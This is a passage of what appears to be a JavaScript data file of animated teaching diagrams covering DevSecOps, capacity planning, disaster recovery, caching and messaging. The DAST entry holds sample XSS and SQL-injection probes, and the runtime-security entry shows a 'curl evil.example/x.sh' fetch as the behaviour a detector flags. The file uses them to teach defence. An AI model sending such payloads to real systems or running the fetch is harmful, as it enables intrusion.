      ['Stop it leaving', [1, 0, '!commit blocked'], [2, 'push protection on too']],
      ['Leaked? Rotate it', [0, 'revoke old key in IAM'], [0, 3, 'store the new key'], [3, 0, 'app reads it at runtime ✓']],
    ],
  },
  'Container Image Scanning': {
    cast: ['CI build', 'Trivy', 'Registry', 'Kubernetes'],
    steps: [
      ['Build the image', [0, 'docker build -t shop/api:1.8']],
      ['Look inside', [0, 1, 'scan shop/api:1.8'], [1, 'debian 11 · 214 packages'], [1, 'python 3.9 · 63 libs']],
      ['Fail on critical', [1, 0, '!CRITICAL openssl CVE'], [0, 'base → python:3.12-slim'], [1, 0, '0 critical ✓']],
      ['Keep re-scanning', [0, 2, 'push shop/api:1.9'], [2, 'nightly re-scan'], [3, 2, 'pull scanned images only']],
    ],
  },
  'SBOM (Software Bill of Materials)': {
    cast: ['CI build', 'Syft', 'Registry', 'Security team'],
    steps: [
      ['Generate the list', [0, 1, 'image shop/api:1.9'], [1, '277 components + licences']],
      ['Store it with the image', [1, 2, 'sbom.cdx.json attached'], [2, 'format: CycloneDX']],
      ['Collect them all', [2, 3, '140 apps · 140 SBOMs']],
      ['Search when news breaks', [3, 'new CVE in xz-utils 5.6.0'], [3, 2, 'who has xz 5.6.0?'], [2, 3, '3 apps · owners notified']],
    ],
  },
  'Image Signing & Provenance': {
    cast: ['Pipeline', 'Cosign', 'Registry', 'Cluster'],
    steps: [
      ['Build and sign', [0, 'build shop/api@sha256:9f2c…'], [0, 1, 'sign (keyless, OIDC)']],
      ['Record how it was built', [1, 'repo · commit 4e1a · run #812'], [1, 'SLSA provenance']],
      ['Store with the image', [1, 2, 'signature + attestation']],
      ['Verify before running', [3, 2, 'verify shop/api@sha256:9f2c'], [2, 3, 'signed by our pipeline ✓'], [3, '!unsigned image → rejected']],
    ],
  },
  'Policy as Code': {
    cast: ['Terraform plan', 'OPA', 'Pipeline', 'Kyverno'],
    steps: [
      ['Write the rule', [1, 'deny: bucket.public == true'], [1, 'deny: runAsRoot == true']],
      ['Keep rules in Git', [1, 'policies/ reviewed in PRs']],
      ['Check before creating', [0, 1, 'aws_s3_bucket.reports (public)'], [1, 2, '!deny: buckets must be private'], [2, 'apply blocked']],
      ['Check the live system too', [3, '!pod runs as root → rejected'], [3, 'audit: 0 violations ✓']],
    ],
  },
  'DAST (Dynamic Testing)': {
    cast: ['ZAP scanner', 'staging.shop.com', 'Report'],
    steps: [
      ['Test a running copy', [1, 'deploy build #812 to staging']],
      ['Find every page and API', [0, 1, 'crawl /, /search, /api/*'], [0, '146 URLs · 22 forms']],
      ['Send tricky inputs', [0, 1, 'GET /search?q=<script>'], [1, 0, '!script echoed into page'], [0, 1, "id=1' OR '1'='1"], [1, 0, '400 rejected ✓']],
      ['Report and re-test', [0, 2, '!HIGH reflected XSS /search'], [2, 'fix: encode output'], [0, 2, 're-test passed ✓']],
    ],
  },
  'Least Privilege': {
    cast: ['Lambda', 'IAM role', 'S3 reports', 'DynamoDB'],
    steps: [
      ['Start with nothing', [1, 'role report-reader · 0 permissions']],
      ['Add exactly what is needed', [1, 'allow s3:GetObject'], [1, 'on reports/* only']],
      ['Short-lived credentials', [0, 1, 'assume role'], [1, 0, 'creds valid 1 h']],
      ['Small blast radius', [0, 2, 'read report.csv ✓'], [0, 3, '!DeleteTable → AccessDenied'], [1, 'unused perms reviewed monthly']],
    ],
  },
  'Runtime Security': {
    cast: ['web pod', 'Falco agent', 'On-call / SIEM'],
    steps: [
      ['Watch what containers do', [1, 'watching syscalls on node-3'], [0, 'normal: python on :8080']],
      ['Compare with rules', [1, 'rule: no shell in web pods']],
      ['Something strange', [0, '!/bin/sh started'], [0, '!curl evil.example/x.sh'], [1, 2, '!CRITICAL shell in web pod']],
      ['Contain and investigate', [2, 0, 'isolate pod (network policy)'], [2, 'snapshot for forensics'], [2, 'incident opened']],
    ],
  },

  // ───────────── Capacity planning ─────────────
  'Utilization': {
    cast: ['EC2 fleet', 'CloudWatch', 'You'],
    steps: [
      ['Choose what to measure', [2, 'CPU · memory · disk · network'], [2, 'per instance + fleet average']],
      ['Collect every minute', [0, 1, 'CPUUtilization (60 s)'], [0, 1, 'mem_used_percent (agent)'], [1, 'stored 15 months']],
      ['Used ÷ available', [1, '6.2 of 10 vCPU = 62%'], [1, '28 of 32 GiB = 87%'], [1, 2, 'memory is the tight one']],
      ['Watch the trend', [1, 2, 'weekly: 48% → 55% → 62%'], [2, 'project: 80% in 6 weeks']],
    ],
  },
  'Baseline': {
    cast: ['Prometheus', 'Baseline', 'Today'],
    steps: [
      ['Weeks of history', [0, 'http_requests_total · 28 days'], [0, 1, '40,320 data points']],
      ['Typical value per hour/day', [1, 'Tue 10:00 ≈ 300 req/s'], [1, 'Sun 03:00 ≈ 20 req/s']],
      ['Note the patterns', [1, 'Mon 09:00 login rush'], [1, '02:00 nightly batch'], [1, 'month-end invoices ×2']],
      ['Compare to spot change', [2, 1, 'Tue 10:00 = 450 req/s'], [1, '!+50% vs normal'], [1, 'check: campaign or attack?']],
    ],
  },
  'Peak Load': {
    cast: ['Analytics', 'Planner', 'Infra'],
    steps: [
      ['Find the busiest moments', [0, 1, 'Black Friday: 4,800 req/s'], [0, 1, 'payday: 2,100 req/s']],
      ['How far above baseline', [1, 'baseline 1,200 req/s'], [1, 'peak = 4× baseline']],
      ['Add what\'s coming', [1, '+ TV campaign 15 Nov'], [1, '+ 20% user growth']],
      ['Cover peak + headroom', [1, 'need ~6,500 req/s'], [1, 2, 'plan: 18 pods → 26 pods'], [2, 'load test at 7,000 req/s ✓']],
    ],
  },
  'Headroom': {
    cast: ['Node A', 'Node B', 'Node C', 'Planner'],
    steps: [
      ['Pick a target max', [3, 'target: ≤ 65% CPU per node']],
      ['The rest is headroom', [0, '60% used · 40% spare'], [1, '62% used'], [2, '58% used']],
      ['Lose one, still OK? (N+1)', [2, '!node C fails'], [0, 'now 90%'], [1, 'now 93%'], [3, 'survives, barely']],
      ['Past target → add capacity', [3, 'avg > 65% for 7 days'], [3, '+1 node (node D)'], [0, 'back to 45%']],
    ],
  },
  'Growth Forecasting': {
    cast: ['Usage history', 'Forecast', 'Capacity plan'],
    steps: [
      ['Plot past months', [0, 'Jan 2.1 TB → Jun 2.8 TB'], [0, 1, 'monthly storage totals']],
      ['Find the growth rate', [1, '+5.9% per month'], [1, 'steady, no spikes']],
      ['Project + add events', [1, 'Dec ≈ 4.0 TB'], [1, '+ EU launch Oct: +0.5 TB'], [1, 'Dec ≈ 4.5 TB']],
      ['Act before the limit', [1, 2, 'limit 4 TB hit in Oct'], [2, 'order + migrate in Sep'], [2, 'review forecast monthly']],
    ],
  },
  'Bottleneck': {
    cast: ['k6 load', 'API pods', 'PostgreSQL', 'Redis'],
    steps: [
      ['Load the system, watch all parts', [0, 1, '2,000 req/s'], [1, 2, 'queries'], [1, 3, 'reads']],
      ['First to max out', [1, 'CPU 45% ok'], [2, '!CPU 100% · p95 1.8 s'], [3, 'CPU 20% ok']],
      ['Fix or scale it', [2, 'add index on orders.user_id'], [2, '+1 read replica'], [2, 'CPU 40% ✓']],
      ['Test again, find the next', [0, 1, '5,000 req/s'], [3, '!network 1 Gbps saturated'], [3, 'next fix: larger node']],
    ],
  },
  'Load Testing': {
    cast: ['k6 / JMeter', 'Staging app', 'Grafana'],
    steps: [
      ['Script real user journeys', [0, 'browse → add to cart → pay'], [0, 'think time 3–8 s']],
      ['Ramp up the load', [0, 1, '100 virtual users'], [0, 1, '500 VUs'], [0, 1, '1,000 VUs']],
      ['Watch latency + errors', [1, 2, 'p95 latency, error %'], [1, 2, 'CPU, DB connections'], [2, 'all green up to 700 VUs']],
      ['Where it bends = capacity', [2, '!800 VUs: p95 250 ms → 2.4 s'], [2, '!errors 0.1% → 4%'], [2, 'capacity ≈ 750 users/node']],
    ],
  },
  'Vertical Scaling': {
    cast: ['db-1 (RDS)', 'You'],
    steps: [
      ['Running short', [0, '!CPU 95% · freeable memory 2%'], [0, '!queries queueing']],
      ['Pick a bigger size', [1, 'db.r6g.large → db.r6g.2xlarge'], [1, '2 → 8 vCPU · 16 → 64 GiB']],
      ['Stop, resize, restart', [1, 0, 'modify instance (maintenance window)'], [0, 'failover to standby (~60 s)'], [0, 'resized ✓']],
      ['Check it helped', [0, 'CPU 35% ✓'], [0, 'p95 query 400 ms → 60 ms'], [1, 'note: there is a max size']],
    ],
  },
  'Horizontal Scaling': {
    cast: ['Users', 'ALB', 'Pod 1', 'Pod 2', 'Redis'],
    steps: [
      ['Make the app stateless', [2, 4, 'sessions → Redis'], [2, 'no local files or memory state']],
      ['Put a load balancer in front', [0, 1, 'HTTPS :443'], [1, 'health check /healthz']],
      ['Add identical servers', [3, '+ pod 2 started'], [1, 3, '/healthz → 200 ✓'], [1, 'pod 2 joins the pool']],
      ['Spread the requests', [1, 2, 'req 1'], [1, 3, 'req 2'], [1, 2, 'req 3'], [3, 4, 'read session ✓']],
    ],
  },
  'Autoscaling': {
    cast: ['metrics-server', 'HPA', 'Deployment'],
    steps: [
      ['Watch a metric', [0, 1, 'avg CPU across pods'], [1, 'polls every 15 s']],
      ['Target, min, max', [1, 'target 60% · min 3 · max 20'], [2, 'running 4 pods']],
      ['Above target → add; below → remove', [0, 1, 'CPU 90%'], [1, 2, 'scale 4 → 6'], [0, 1, 'CPU 25% (10 min later)'], [1, 2, 'scale 6 → 3']],
      ['Keep min high enough', [2, 'new pod ready in ~45 s'], [2, 'new node in ~3 min'], [1, 'min 3 covers the gap']],
    ],
  },
  'Right-sizing': {
    cast: ['Compute Optimizer', 'You', 'Instances'],
    steps: [
      ['Review weeks of usage', [0, 1, '14 days CPU + memory'], [0, 1, '120 instances analysed']],
      ['Find misfits', [1, 'web-1: m5.2xl at 8% CPU'], [1, 'db-2: r5.large at 92% mem'], [1, '31 over-provisioned']],
      ['Move to a better size', [1, 2, 'web-1 → m5.large'], [1, 2, 'db-2 → r5.xlarge'], [2, 'changes in maintenance window']],
      ['Watch, repeat quarterly', [2, 'p95 latency unchanged ✓'], [1, 'bill −$4,200/month'], [1, 'review again next quarter']],
    ],
  },
  'Reserved Capacity & Commitments': {
    cast: ['Cost Explorer', 'Savings Plan', 'On-demand/Spot'],
    steps: [
      ['Find the steady baseline', [0, 'never below 20 instances'], [0, 'baseline spend $14/hour']],
      ['Commit for the baseline', [0, 1, 'commit $14/h · 3 years'], [1, '~50% cheaper than on-demand']],
      ['Spikes stay flexible', [0, 2, 'peaks: on-demand'], [0, 2, 'batch jobs: Spot (−70%)']],
      ['Review as usage changes', [1, 'utilization 98% ✓'], [0, 'quarterly: grow commitment?']],
    ],
  },
  'Quotas & Limits': {
    cast: ['Service Quotas', 'Capacity plan', 'AWS Support'],
    steps: [
      ['List quotas per region', [0, 'eu-west-1: 64 vCPU (On-Demand)'], [0, 'Elastic IPs: 5 · VPCs: 5']],
      ['Compare with peak forecast', [1, 0, 'Black Friday needs 96 vCPU'], [0, '!64 < 96 → launches would fail']],
      ['Ask early', [1, 2, 'increase to 128 vCPU'], [2, 'review (can take days)'], [2, 1, 'approved ✓']],
      ['Alert at ~80%', [0, 'CloudWatch alarm at 80% used'], [0, 1, 'alert at 103/128 vCPU']],
    ],
  },

  // ───────────── Disaster recovery ─────────────
  'RPO (Recovery Point Objective)': {
    cast: ['Business owner', 'Architect', 'Backups'],
    steps: [
      ['How much data can we lose?', [1, 0, 'how many orders could we lose?'], [0, 1, 'at most 15 minutes']],
      ['Write it as time', [1, 'RPO = 15 min (orders DB)'], [1, 'RPO = 24 h (analytics)']],
      ['Back up at least that often', [1, 2, 'PITR: log backups every 5 min'], [2, 'cross-region copy hourly']],
      ['Prove it with real restores', [2, 'restore test to 14:05'], [2, 'data lost: 4 min ✓'], [2, 1, 'meets RPO']],
    ],
  },
  'RTO (Recovery Time Objective)': {
    cast: ['Business owner', 'Architect', 'DR plan'],
    steps: [
      ['Cost of downtime', [0, 'checkout down = $20k/hour'], [0, 'reporting down = low impact']],
      ['Agree a max outage', [0, 1, 'checkout back within 1 h'], [1, 'RTO = 1 h']],
      ['Choose a strategy to match', [1, 2, 'warm standby in eu-central-1'], [2, 'backup & restore too slow (6 h)']],
      ['Time real drills', [2, 'drill: failover 38 min ✓'], [2, 'DNS TTL 60 s'], [2, 1, 'within RTO']],
    ],
  },
  'High Availability vs DR': {
    cast: ['Zone a', 'Zone b', 'Other region'],
    steps: [
      ['HA: copies across zones', [0, 'app + RDS primary'], [1, 'app + RDS standby'], [0, 1, 'sync replication']],
      ['Zone fails → seconds to switch', [0, '!eu-west-1a down'], [1, 'standby promoted (~60 s)'], [1, 'ALB sends all traffic']],
      ['DR: a copy in another region', [1, 2, 'async replica + backups'], [2, 'eu-central-1']],
      ['Region lost → follow the DR plan', [1, '!whole region down'], [2, 'run DR runbook'], [2, 'recovered in ~1 h']],
    ],
  },
  'Backups & the 3-2-1 Rule': {
    cast: ['Production DB', 'Snapshots', 'S3 (other acct)'],
    steps: [
      ['3 copies', [0, 'copy 1: live data'], [0, 1, 'copy 2: nightly snapshot'], [0, 2, 'copy 3: export']],
      ['2 kinds of storage', [1, 'EBS snapshots'], [2, 'S3 objects (Glacier after 30 d)']],
      ['1 offsite', [2, 'different region + account'], [2, 'Object Lock: no deletes']],
      ['Test restores', [2, 0, 'monthly restore to test env'], [0, 'row counts match ✓']],
    ],
  },
  'Snapshots': {
    cast: ['EBS volume', 'Snapshots', 'DR region', 'New volume'],
    steps: [
      ['Capture a moment', [0, 1, 'snap-01 09:00 (full, 200 GB)']],
      ['Then only changes', [0, 1, 'snap-02 10:00 (+2 GB)'], [0, 1, 'snap-03 11:00 (+1 GB)'], [1, 'pay only for changed blocks']],
      ['Schedule + copy away', [1, 'DLM policy: hourly, keep 24'], [1, 2, 'copy snap-03 to DR']],
      ['Recover from it', [2, 3, 'create volume from snap-03'], [3, 'attach + mount'], [3, 'data as of 11:00 ✓']],
    ],
  },
  'Replication': {
    cast: ['Primary', 'Standby (AZ b)', 'Replica (region 2)'],
    steps: [
      ['Every change is copied', [0, 'UPDATE price = 9 WHERE id=7'], [0, 'write to WAL']],
      ['Sync: wait for the replica', [0, 1, 'WAL record'], [1, 0, 'flushed ✓'], [0, 'COMMIT returned to app']],
      ['Async: send moments later', [0, 2, 'WAL stream (lag ~1 s)'], [2, 'may miss the last second']],
      ['Primary fails → promote', [0, '!primary crashed'], [1, 'promoted to primary'], [1, 'app reconnects via DNS']],
    ],
  },
  'Immutable Backups': {
    cast: ['Backup vault', 'Admin', 'Ransomware'],
    steps: [
      ['Turn on write-once storage', [0, 'S3 Object Lock (compliance)'], [0, 'or AWS Backup Vault Lock']],
      ['Set retention', [0, 'retain 30 days'], [0, 'no one can shorten it']],
      ['Nobody can delete early', [1, 0, '!delete backup → AccessDenied'], [2, 0, '!overwrite/encrypt → denied'], [0, 'backups intact ✓']],
      ['Separate account + creds', [0, 'isolated backup account'], [0, 'separate MFA, no daily logins']],
    ],
  },
  'Backup & Restore': {
    cast: ['eu-west-1', 'eu-central-1'],
    steps: [
      ['Back up data + IaC elsewhere', [0, 1, 'nightly DB snapshot copy'], [0, 1, 'S3 cross-region replication'], [1, 'Terraform code in Git']],
      ['Nothing runs in DR', [1, 'no servers · storage only'], [1, 'cost: ~$200/month']],
      ['Disaster: build + restore', [0, '!region outage'], [1, 'terraform apply (VPC, EKS, RDS)'], [1, 'restore DB from snapshot']],
      ['Takes hours', [1, 'RTO ~4–8 h'], [1, 'RPO = last backup (24 h)']],
    ],
  },
  'Pilot Light': {
    cast: ['eu-west-1', 'eu-central-1', 'Route 53'],
    steps: [
      ['Keep the database replicated', [0, 1, 'Aurora Global DB (~1 s lag)'], [0, 1, 'AMIs + images copied']],
      ['App servers off', [1, 'DB on · app ASG at 0'], [1, 'cost: ~15% of prod']],
      ['Disaster: start the app', [0, '!region down'], [1, 'promote DB to writer'], [1, 'ASG 0 → 12 instances']],
      ['Move traffic (tens of minutes)', [2, 'health check fails on primary'], [2, 1, 'shop.com → DR ALB'], [1, 'serving ~30 min later']],
    ],
  },
  'Warm Standby': {
    cast: ['eu-west-1', 'eu-central-1', 'Route 53'],
    steps: [
      ['Full stack, small size', [1, 'EKS 3 nodes · DB replica'], [1, 'everything on, at ~20%']],
      ['Live data → testable anytime', [0, 1, 'continuous replication'], [1, 'synthetic tests every 5 min ✓']],
      ['Disaster: scale up', [0, '!region down'], [1, 'promote DB'], [1, 'nodes 3 → 15 (autoscaler)']],
      ['Switch traffic (minutes)', [2, 1, 'failover record → DR'], [1, 'full traffic in ~10 min']],
    ],
  },
  'Active/Active (Multi-Site)': {
    cast: ['EU region', 'Route 53', 'US region'],
    steps: [
      ['Full stack in each region', [0, 'EKS + DynamoDB global table'], [2, 'EKS + DynamoDB global table']],
      ['Nearest or healthiest region', [1, 0, 'users in Paris → EU'], [1, 2, 'users in Ohio → US'], [1, 'latency-based routing']],
      ['Keep data in sync', [0, 2, 'replicate writes (~1 s)'], [2, 0, 'replicate writes'], [0, 'last-writer-wins conflicts']],
      ['Region fails → others carry on', [0, '!EU down'], [1, 'health check fails'], [1, 2, 'all users → US']],
    ],
  },
  'Failover & Failback': {
    cast: ['Primary site', 'Health checks', 'Route 53', 'DR site'],
    steps: [
      ['Detect the failure', [1, 0, 'GET /healthz'], [0, '!timeout ×3 (90 s)'], [1, 'declare primary unhealthy']],
      ['Fail over', [1, 3, 'promote DR database'], [1, 2, 'flip shop.com → DR'], [2, 'TTL 60 s']],
      ['Run from DR while you repair', [3, 'serving 100% of users'], [0, 'fix: replace failed storage']],
      ['Fail back, planned', [3, 0, 'resync new data'], [2, 0, 'traffic back (Sun 02:00)'], [3, 'return to standby']],
    ],
  },
  'Runbook': {
    cast: ['Runbook (wiki)', 'On-call', 'Systems'],
    steps: [
      ['Every step, exact commands', [0, '1. aws rds failover-db-cluster'], [0, '2. update Route 53 record'], [0, '3. verify /healthz']],
      ['Who declares, who to call', [0, 'owner: platform team'], [0, 'call: DBA, comms lead']],
      ['Reachable during the outage', [0, 'copy outside the failed region'], [0, 'PDF in incident channel']],
      ['Update after drills + changes', [1, 2, 'follow steps 1–3 ✓'], [1, 0, 'step 2 outdated → fixed'], [0, 'last reviewed: 3 Nov']],
    ],
  },
  'DR Testing': {
    cast: ['Game day', 'Team', 'Runbook', 'Results'],
    steps: [
      ['Pick a scenario', [0, 'simulate: eu-west-1 lost'], [0, 1, 'announce window Sat 10:00']],
      ['Recover using only the runbook', [1, 2, 'follow steps'], [2, 1, 'step 4: promote DB']],
      ['Time it, check data', [1, 3, 'RTO 47 min (target 60) ✓'], [1, 3, 'RPO 6 min (target 15) ✓']],
      ['Fix, update, repeat', [3, '!step 3 used an old ARN'], [3, 2, 'runbook fixed'], [0, 'next drill in 3 months']],
    ],
  },

  // ───────────── Caching ─────────────
  'Cache': {
    cast: ['Product page', 'Redis', 'PostgreSQL'],
    steps: [
      ['Ask for data', [0, 1, 'GET product:42']],
      ['Check the cache first', [1, 'key product:42 in memory?']],
      ['There → instant reply', [1, 0, '{"name":"Desk"} in 0.4 ms'], [0, 'page rendered fast']],
      ['Not there → fetch + save', [1, 0, 'nil (miss)'], [0, 2, 'SELECT … WHERE id=42'], [2, 0, 'row in 35 ms'], [0, 1, 'SET product:42 EX 600']],
    ],
  },
  'Cache Hit & Cache Miss': {
    cast: ['App', 'Redis', 'Database'],
    steps: [
      ['Each lookup: hit or miss', [0, 1, 'GET user:7 → hit'], [0, 1, 'GET user:9 → miss']],
      ['Misses cost a trip', [0, 2, 'SELECT user 9 (30 ms)'], [0, 1, 'SET user:9']],
      ['Hit ratio = hits ÷ lookups', [1, 'keyspace_hits 9,000'], [1, 'keyspace_misses 1,000'], [1, 'hit ratio = 90%']],
      ['Falling ratio = investigate', [1, '!ratio 90% → 60%'], [1, 'TTL too short? evictions?'], [2, '!DB CPU climbing']],
    ],
  },
  'TTL (Time to Live)': {
    cast: ['App', 'Redis', 'Pricing DB'],
    steps: [
      ['Cached with an expiry', [0, 2, 'SELECT price sku-7'], [0, 1, 'SET price:sku-7 19.99 EX 300']],
      ['Served from cache until then', [0, 1, 'GET price:sku-7'], [1, 0, '19.99 (TTL 212 s left)']],
      ['Expired → next request fetches', [1, 'price:sku-7 expired'], [0, 1, 'GET → nil'], [0, 2, 'fresh price 17.99']],
      ['Short TTL for fast-changing data', [1, 'stock levels: 10 s'], [1, 'prices: 5 min'], [1, 'logo, fonts: 1 day']],
    ],
  },
  'Cache Invalidation': {
    cast: ['Admin', 'App', 'Redis', 'Database'],
    steps: [
      ['The data changes', [0, 1, 'set price sku-7 → $9'], [1, 3, 'UPDATE products SET price=9']],
      ['Delete the cached copy', [1, 2, 'DEL price:sku-7'], [2, 'old $12 gone']],
      ['Next read loads the new value', [1, 2, 'GET price:sku-7 → miss'], [1, 3, 'SELECT → $9'], [1, 2, 'SET price:sku-7 9']],
      ['CDNs: purge or rename files', [1, 'CloudFront invalidation /app.js'], [1, 'or ship app.4f9c1.js']],
    ],
  },
  'Cache-Aside (Lazy Loading)': {
    cast: ['App', 'Redis', 'PostgreSQL'],
    steps: [
      ['Look in the cache', [0, 1, 'GET user:42']],
      ['Hit → return it', [1, 0, '{"id":42,"name":"Ana"}'], [0, 'done in ~1 ms']],
      ['Miss → read the database', [1, 0, 'nil (miss)'], [0, 2, 'SELECT * FROM users WHERE id=42'], [2, 0, 'row (25 ms)']],
      ['Save with a TTL', [0, 1, 'SET user:42 {…} EX 600'], [0, 'return to the caller'], [1, 'next read is a hit']],
    ],
  },
  'Write-Through': {
    cast: ['App', 'Cache layer', 'Database'],
    steps: [
      ['Write new data', [0, 'user updates address']],
      ['Into the cache', [0, 1, 'PUT address:42 {…}'], [1, 'cache updated']],
      ['And the database, together', [1, 2, 'UPDATE addresses …'], [2, 1, 'committed ✓'], [1, 0, 'write ok (both)']],
      ['Reads are always fresh', [0, 1, 'GET address:42'], [1, 0, 'new address ✓ (hit)']],
    ],
  },
  'Write-Behind (Write-Back)': {
    cast: ['App', 'Redis', 'Queue', 'Database'],
    steps: [
      ['Write to cache, instant reply', [0, 1, 'INCR views:post-9'], [1, 0, '101 (0.2 ms)']],
      ['Changes are queued', [1, 2, 'views:post-9 = 101, 102, 103 …'], [2, '5,000 changes buffered']],
      ['Saved later in batches', [2, 3, 'batch UPDATE every 30 s'], [3, '1 write instead of 5,000']],
      ['Until then, cache is the only copy', [1, '!Redis crashes now'], [3, '!last 30 s of views lost']],
    ],
  },
  'Eviction Policies (LRU, LFU)': {
    cast: ['New key', 'Redis (maxmemory)', 'Evicted'],
    steps: [
      ['Memory is full', [1, 'used 4 GB of 4 GB'], [1, 'keys: A B C D']],
      ['New item needs space', [0, 1, 'SET E']],
      ['Policy picks a victim', [1, 'allkeys-lru'], [1, 'B unused for 3 h']],
      ['Out with the old', [1, 2, 'evict B'], [1, 'keys: A C D E'], [1, 'LFU would drop least-used']],
    ],
  },
  'Browser & HTTP Caching': {
    cast: ['Browser', 'Browser cache', 'shop.com'],
    steps: [
      ['Server sends caching headers', [0, 2, 'GET /style.css'], [2, 0, 'Cache-Control: max-age=3600'], [2, 0, 'ETag: "v7"']],
      ['Browser stores it', [0, 1, 'save style.css (fresh 1 h)']],
      ['Fresh → no request at all', [0, 1, 'style.css?'], [1, 0, 'from disk cache (0 ms)'], [0, 'no network']],
      ['Stale → "changed?" → 304', [0, 2, 'If-None-Match: "v7"'], [2, 0, '304 Not Modified (no body)'], [0, 'reuse + fresh for 1 h']],
    ],
  },
  'CDN Caching': {
    cast: ['User (Mumbai)', 'CloudFront edge', 'S3 origin (US)'],
    steps: [
      ['Request a file', [0, 1, 'GET /video/intro.mp4']],
      ['Nearest edge checks', [1, 'BOM edge: in cache?']],
      ['Hit → served in ms', [1, 0, 'X-Cache: Hit · 12 ms']],
      ['Miss → fetch, cache, serve', [1, 2, 'GET intro.mp4 (220 ms)'], [2, 1, 'Cache-Control: max-age=86400'], [1, 0, 'X-Cache: Miss'], [1, 'cached for next 24 h']],
    ],
  },
  'In-Memory Cache': {
    cast: ['App', 'ElastiCache Redis', 'Database'],
    steps: [
      ['Run a cache server', [1, 'cache.r7g.large · 13 GB RAM'], [0, 1, 'connect :6379 (TLS)']],
      ['Store hot data as key-values', [0, 2, 'SELECT product 9 (30 ms)'], [0, 1, 'SET product:9 {…} EX 900']],
      ['Reads from memory (≤ 1 ms)', [0, 1, 'GET product:9'], [1, 0, '{…} in 0.3 ms']],
      ['Temporary by nature', [1, '!node restart → cache empty'], [0, 2, 'cold reads hit DB again'], [1, 'refills on demand']],
    ],
  },
  'Distributed Cache': {
    cast: ['App servers', 'Shard 1', 'Shard 2', 'Shard 3'],
    steps: [
      ['Keys split by hash', [0, 1, 'user:1 (slot 812)'], [0, 2, 'cart:7 (slot 6,104)'], [0, 3, 'sess:9 (slot 12,500)']],
      ['Everyone shares one cluster', [0, '20 app pods → same cluster'], [0, 'any pod sees cart:7']],
      ['More nodes = more memory', [3, '+ shard 4 joins'], [3, 'slots rebalanced']],
      ['Replicas survive a loss', [2, '!shard 2 primary down'], [2, 'replica promoted (~10 s)'], [0, 2, 'cart:7 ✓']],
    ],
  },
  'Cache Stampede (Thundering Herd)': {
    cast: ['500 requests', 'Redis', 'Database'],
    steps: [
      ['A hot key expires', [1, '!homepage:feed expired']],
      ['Hundreds miss at once', [0, 1, '500 × GET homepage:feed'], [1, 0, 'nil ×500']],
      ['All hit the database', [0, 2, '!500 identical heavy queries'], [2, '!CPU 100% · timeouts']],
      ['Fix: lock, early refresh, jitter', [0, 1, 'SET lock NX (1 winner)'], [0, 2, '1 query'], [1, 0, 'others wait, then hit']],
    ],
  },
  'Cache Warming': {
    cast: ['Warm-up job', 'Redis', 'Users'],
    steps: [
      ['Find the most requested data', [0, 'top 1,000 products (logs)'], [0, 'home + category pages']],
      ['Load it before traffic', [0, 1, 'pipeline 1,000 SETs at deploy'], [1, 'warm ✓']],
      ['Hits from request one', [2, 1, 'GET product:7'], [1, 2, 'hit ✓ (0.4 ms)']],
      ['Refresh before expiry', [0, 1, 'refresh every 50 min (TTL 60)'], [1, 'never goes cold']],
    ],
  },

  // ───────────── Messaging ─────────────
  'Message': {
    cast: ['Orders svc', 'SQS / Kafka', 'Email svc'],
    steps: [
      ['Create a message', [0, '{"type":"OrderPlaced",'], [0, '"orderId":981,"total":49.99}'], [0, 'id: 7f3c · time: 10:04:12']],
      ['Hand it off — no direct call', [0, 1, 'SendMessage'], [1, 0, 'MessageId 7f3c ✓'], [0, 'carries on immediately']],
      ['Stored safely', [1, 'written to disk'], [1, 'copied across 3 zones']],
      ['Picked up when ready', [2, 1, 'ReceiveMessage'], [1, 2, 'OrderPlaced 981'], [2, 'send confirmation email']],
    ],
  },
  'Message Queue': {
    cast: ['Upload API', 'SQS queue', 'Worker 1', 'Worker 2'],
    steps: [
      ['Add to the end', [0, 1, 'resize img-1'], [0, 1, 'resize img-2'], [0, 1, 'resize img-3']],
      ['Held until a consumer is ready', [1, '3 messages waiting'], [1, 'kept up to 4 days']],
      ['Each message to one worker', [2, 1, 'poll'], [1, 2, 'img-1'], [3, 1, 'poll'], [1, 3, 'img-2']],
      ['Done → removed; busy → add workers', [2, 1, 'DeleteMessage img-1 ✓'], [1, 'backlog 2,000 → scale out'], [3, 'KEDA: +6 workers']],
    ],
  },
  'Publish/Subscribe (Pub/Sub)': {
    cast: ['Checkout', 'SNS topic', 'Billing', 'Shipping', 'Analytics'],
    steps: [
      ['Subscribe to topics', [2, 1, 'subscribe orders-topic'], [3, 1, 'subscribe orders-topic']],
      ['Publish to the topic', [0, 1, 'Publish OrderPlaced {id: 981}'], [0, 'no idea who listens']],
      ['Everyone gets a copy', [1, 2, 'OrderPlaced 981'], [1, 3, 'OrderPlaced 981'], [2, 'charge card'], [3, 'create shipment']],
      ['Add subscribers freely', [4, 1, 'subscribe (new team)'], [1, 4, 'OrderPlaced 981'], [0, 'checkout unchanged']],
    ],
  },
  'Message Broker': {
    cast: ['Producer', 'RabbitMQ', 'orders queue', 'audit queue'],
    steps: [
      ['Producers send', [0, 1, 'publish → exchange "events"'], [0, 1, 'routing key order.created']],
      ['Stored durably', [1, 'persistent message'], [1, 'quorum queue: 3 nodes']],
      ['Routed by rules', [1, 2, 'binding order.* → orders'], [1, 3, 'binding # → audit']],
      ['Redelivered if not confirmed', [2, 1, 'ack ✓'], [3, '!consumer crashed, no ack'], [1, 3, 'redeliver (redelivered=true)']],
    ],
  },
  'Event Streaming': {
    cast: ['Clickstream', 'Kafka topic', 'Fraud svc', 'Data lake'],
    steps: [
      ['Append to the log', [0, 1, 'event offset 1,041'], [0, 1, 'event offset 1,042']],
      ['Kept for retention, not deleted', [1, 'retention.ms = 7 days'], [1, 'offsets 0 … 1,042 kept']],
      ['Each consumer has its own offset', [2, 'group fraud: offset 1,042'], [3, 'group lake: offset 870']],
      ['Live, catch up, or replay', [1, 2, '1,042 (live)'], [1, 3, '871 → 1,042 catching up'], [3, 'or reset to 0 and replay']],
    ],
  },
  'Partitions & Consumer Groups': {
    cast: ['Producer', 'Partition 0', 'Partition 1', 'Consumer A', 'Consumer B'],
    steps: [
      ['A topic, split into partitions', [1, 'orders-0 (ordered log)'], [2, 'orders-1 (ordered log)']],
      ['Key hash picks the partition', [0, 1, 'key user-7 → p0'], [0, 2, 'key user-3 → p1'], [0, 1, 'key user-7 → p0 again']],
      ['One reader per partition', [1, 3, 'group "billing" reads p0'], [2, 4, 'group "billing" reads p1']],
      ['More consumers ≤ partitions', [4, '!consumer C would sit idle'], [4, 'need more? add partitions']],
    ],
  },
  'Fan-Out': {
    cast: ['Orders', 'SNS topic', 'email-queue', 'stock-queue', 'analytics-q'],
    steps: [
